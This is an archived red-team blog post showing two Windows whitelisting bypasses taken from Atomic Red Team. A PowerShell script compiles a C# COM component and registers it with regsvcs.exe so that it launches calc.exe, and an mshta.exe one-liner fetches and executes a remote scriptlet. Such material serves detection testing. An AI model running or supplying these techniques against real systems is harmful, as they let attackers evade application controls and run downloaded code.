---
title: Mshta_RegSvcsRegAsmBypass
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/mshta-RegSvcsRegAsmBypass.html
published_at: '2018-01-17'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- windows
- ATT&CK
summary: 'demon.ps1 Github : <https://github.com/redcanaryco/atomic-red-team/blob/master/Windows/Payloads/RegSvcsRegAsmBypass.cs>
  RegSvcsRegAsmBypass.cs'
license: 版权归原作者所有
content_hash: sha256:98256b189b93eb5e0fb0dd376b4a122c5fe12201833ad01832a48c00ec5a4d1f
---

> **原文标题**：Mshta_RegSvcsRegAsmBypass
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/mshta-RegSvcsRegAsmBypass.html>
> **发布日期**：2018-01-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/7fd532a8d32ff025ea824eeaa3e3d9b7.jpg)

## regsvcs.exe

demon.ps1

```
$key = 'BwIAAAAkAABSU0EyAAQAAAEAAQBhXtvkSeH85E31z64cAX+X2PWGc6DHP9VaoD13CljtYau9SesUzKVLJdHphY5ppg5clHIGaL7nZbp6qukLH0lLEq
/vW979GWzVAgSZaGVCFpuk6p1y69cSr3STlzljJrY76JIjeS4+RhbdWHp99y8QhwRllOC0qu/WxZaffHS2te/PKzIiTuFfcP46qxQoLR8s3QZhAJBnn9TGJkbi
x8MTgEt7hD1DC2hXv7dKaC531ZWqGXB54OnuvFbD5P2t+vyvZuHNmAy3pX0BDXqwEfoZZ+hiIk1YUDSNOE79zwnpVP1+BN0PK5QCPCS+6zujfRlQpJ+nfHLLi
cweJ9uT7OG3g/P+JpXGN0/+Hitolufo7Ucjh+WvZAU//dzrGny5stQtTmLxdhZbOsNDJpsqnzwEUfL5+o8OhujBHDm/ZQ0361mVsSVWrmgDPKHGGRx+7Fbd
gpBEq3m15/4zzg343V9NBwt1+qZU+TSVPU0wRvkWiZRerjmDdehJIboWsx4V8aiWx8FPPngEmNz89tBAQ8zbIrJFfmtYnj1fFmkNu3lglOefcacyYEHPX/t
qcBuBIg/cpcDHps/6SGCCciX3tufnEeDMAQjmLku8X4zHcgJx6FpVK7qeEuvyV0OGKvNor9b/WKQHIHjkzG+z6nWHMoMYV5VMTZ0jLM5aZQ6ypwmFZaNmtL
6KDzKv8L1YN2TkKjXEoWulXNliBpelsSJyuICplrCTPGGSxPGihT3rpZ9tbLZUefrFnLNiHfVjNi53Yg4='
$Content = [System.Convert]::FromBase64String($key)
Set-Content key.snk -Value $Content -Encoding Byte
C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /r:System.EnterpriseServices.dll /target:library /out:regsvcs.dll /keyfile:key.snk RegSvcsRegAsmBypass.cs
C:\Windows\Microsoft.NET\Framework\v4.0.30319\regsvcs.exe regsvcs.dll
```

Github : <https://github.com/redcanaryco/atomic-red-team/blob/master/Windows/Payloads/RegSvcsRegAsmBypass.cs>

RegSvcsRegAsmBypass.cs

```stylus
using System;
using System.EnterpriseServices;
using System.Runtime.InteropServices;
namespace regsvcser
{
    public class Bypass : ServicedComponent
    {
        public Bypass() { Console.WriteLine("I am a basic COM Object"); }
		[ComRegisterFunction] //This executes if registration is successful
		public static void RegisterClass ( string key )
		{
			System.Diagnostics.Process.Start("calc.exe");
		}
		[ComUnregisterFunction] //This executes if registration fails
		public static void UnRegisterClass ( string key )
		{
			System.Diagnostics.Process.Start("calc.exe");
		}
    }

}
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1516196533988.jpg)

## mshta.exe

```stylus
mshta.exe javascript:a=GetObject("script:https://raw.githubusercontent.com/redcanaryco/atomic-red-team/atomic-dev-cs/Windows/Payloads/mshta.sct").Exec();close();
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/61EF8F4066E2C47D823299E7D9B7C121.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/DB6212DEA5763595C96DB3BE85ABD29A.jpg)
